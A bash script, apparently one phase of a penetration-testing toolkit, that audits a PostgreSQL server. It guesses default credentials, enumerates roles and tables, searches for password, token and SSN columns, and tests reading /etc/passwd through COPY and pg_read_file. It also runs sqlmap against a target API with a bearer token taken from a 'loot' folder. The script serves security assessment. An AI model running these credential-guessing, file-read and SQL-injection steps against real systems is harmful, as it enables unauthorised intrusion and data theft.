#!/usr/bin/env bash
# Phase 4: PostgreSQL Security Testing
# Usage: ./scripts/db_test.sh
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")/.." && pwd)"
source "$SCRIPT_DIR/config.env" 2>/dev/null || { echo "Copy config.env.example to config.env first"; exit 1; }
OUT="$SCRIPT_DIR/db"
LOOT="$SCRIPT_DIR/loot"

info() { echo "[*] $*"; }
ok()   { echo "[✓] $*"; }
warn() { echo "[!] $*"; }
vuln() { echo "[VULN] $*" | tee -a "$OUT/findings.txt"; }

PG="PGPASSWORD=${PG_PASS:-} psql -h ${PG_HOST:-localhost} -p ${PG_PORT:-5432} -U ${PG_USER:-postgres} -d ${PG_DB:-postgres}"

# ── Connection Test ────────────────────────────────────────────────────────────
pg_connect() {
  info "Testing PostgreSQL connection..."
  $PG -c "SELECT version();" 2>/dev/null | tee "$OUT/pg_version.txt" \
    && ok "Connected to PostgreSQL" \
    || { warn "Cannot connect — check config.env PG_* vars"; return 1; }
}

# ── Default Credential Check ───────────────────────────────────────────────────
default_creds() {
  info "Checking default PostgreSQL credentials..."
  local creds=("postgres:postgres" "postgres:password" "postgres:" "admin:admin" "keycloak:keycloak")
  for cred in "${creds[@]}"; do
    u="${cred%%:*}"; p="${cred##*:}"
    result=$(PGPASSWORD="$p" psql -h "${PG_HOST:-localhost}" -p "${PG_PORT:-5432}" \
      -U "$u" -d postgres -c "SELECT 1;" 2>&1)
    if echo "$result" | grep -q "^(1 row)"; then
      vuln "Default credentials work: $u:$p"
    fi
  done
}

# ── Privilege Enumeration ──────────────────────────────────────────────────────
enum_privs() {
  info "Enumerating privileges..."
  # Current user info
  $PG -c "SELECT current_user, session_user, pg_is_in_recovery();" \
    2>/dev/null | tee "$OUT/current_user.txt" || true

  # All users and roles
  $PG -c "\du" 2>/dev/null | tee "$OUT/users_roles.txt" || true

  # Superuser check
  $PG -c "SELECT rolname, rolsuper, rolcreaterole, rolcreatedb FROM pg_roles WHERE rolname=current_user;" \
    2>/dev/null | tee "$OUT/my_privs.txt" || true

  # Databases
  $PG -c "\l" 2>/dev/null | tee "$OUT/databases.txt" || true

  ok "Privileges → $OUT/"
}

# ── Schema & Table Enumeration ─────────────────────────────────────────────────
enum_schema() {
  info "Enumerating schemas and tables..."
  $PG -c "SELECT table_schema, table_name FROM information_schema.tables WHERE table_schema NOT IN ('pg_catalog','information_schema') ORDER BY 1,2;" \
    2>/dev/null | tee "$OUT/tables.txt" || true
  ok "Tables → $OUT/tables.txt"
}

# ── Sensitive Data Search ──────────────────────────────────────────────────────
sensitive_data() {
  info "Searching for sensitive data patterns..."
  local queries=(
    "SELECT table_name FROM information_schema.tables WHERE table_name ILIKE '%password%' OR table_name ILIKE '%secret%' OR table_name ILIKE '%token%' OR table_name ILIKE '%credential%';"
    "SELECT column_name, table_name FROM information_schema.columns WHERE column_name ILIKE '%password%' OR column_name ILIKE '%secret%' OR column_name ILIKE '%token%' OR column_name ILIKE '%ssn%';"
  )
  for q in "${queries[@]}"; do
    $PG -c "$q" 2>/dev/null | tee -a "$OUT/sensitive_columns.txt" || true
  done
  ok "Sensitive columns → $OUT/sensitive_columns.txt"
}

# ── PostgreSQL Privilege Escalation Checks ─────────────────────────────────────
privesc_checks() {
  info "Privilege escalation checks..."

  # COPY TO/FROM (file read/write as superuser)
  $PG -c "COPY (SELECT 1) TO '/tmp/pg_test_write';" 2>&1 \
    | grep -v "ERROR" | grep -v "^$" && vuln "COPY TO filesystem works (file write as postgres user)"

  $PG -c "COPY pg_test FROM '/etc/passwd';" 2>&1 \
    | grep -v "ERROR" | grep -v "^$" && vuln "COPY FROM filesystem works (file read)"

  # pg_read_file
  $PG -c "SELECT pg_read_file('/etc/passwd');" 2>/dev/null \
    | tee -a "$OUT/pg_read_file.txt" | grep -q "root" && vuln "pg_read_file('/etc/passwd') succeeded"

  # SECURITY DEFINER functions
  $PG -c "SELECT proname, proowner::regrole, prosecdef FROM pg_proc WHERE prosecdef=true;" \
    2>/dev/null | tee "$OUT/security_definer_funcs.txt" || true
}

# ── SQLi via Web ───────────────────────────────────────────────────────────────
sqlmap_scan() {
  info "Running sqlmap against target API..."
  local token
  token=$(cat "$SCRIPT_DIR/loot/access_token.txt" 2>/dev/null || echo "")
  local cookie_opt=""
  [[ -n "$token" ]] && cookie_opt="--header=Authorization: Bearer $token"

  sqlmap -u "${TARGET_URL}/api/" \
    --crawl=2 \
    --level=3 \
    --risk=2 \
    --dbms=postgresql \
    --batch \
    $cookie_opt \
    --output-dir="$OUT/sqlmap/" \
    2>/dev/null || warn "sqlmap scan completed with errors"
  ok "sqlmap → $OUT/sqlmap/"
}

# ── pg_hba.conf Exposure ───────────────────────────────────────────────────────
hba_check() {
  info "Checking pg_hba.conf configuration..."
  $PG -c "SELECT line_number, type, database, user_name, address, auth_method FROM pg_hba_file_rules;" \
    2>/dev/null | tee "$OUT/pg_hba_rules.txt" || true

  # Trust authentication?
  if grep -q "trust" "$OUT/pg_hba_rules.txt" 2>/dev/null; then
    vuln "pg_hba.conf has 'trust' authentication entries"
  fi
}

main() {
  mkdir -p "$OUT" "$LOOT"
  echo "# DB Findings $(date)" > "$OUT/findings.txt"
  pg_connect || exit 0
  default_creds
  enum_privs
  enum_schema
  sensitive_data
  privesc_checks
  hba_check
  sqlmap_scan
  echo ""
  echo "DB findings → $OUT/findings.txt"
}

if [[ $# -gt 0 ]]; then
  "$@"
else
  main
fi
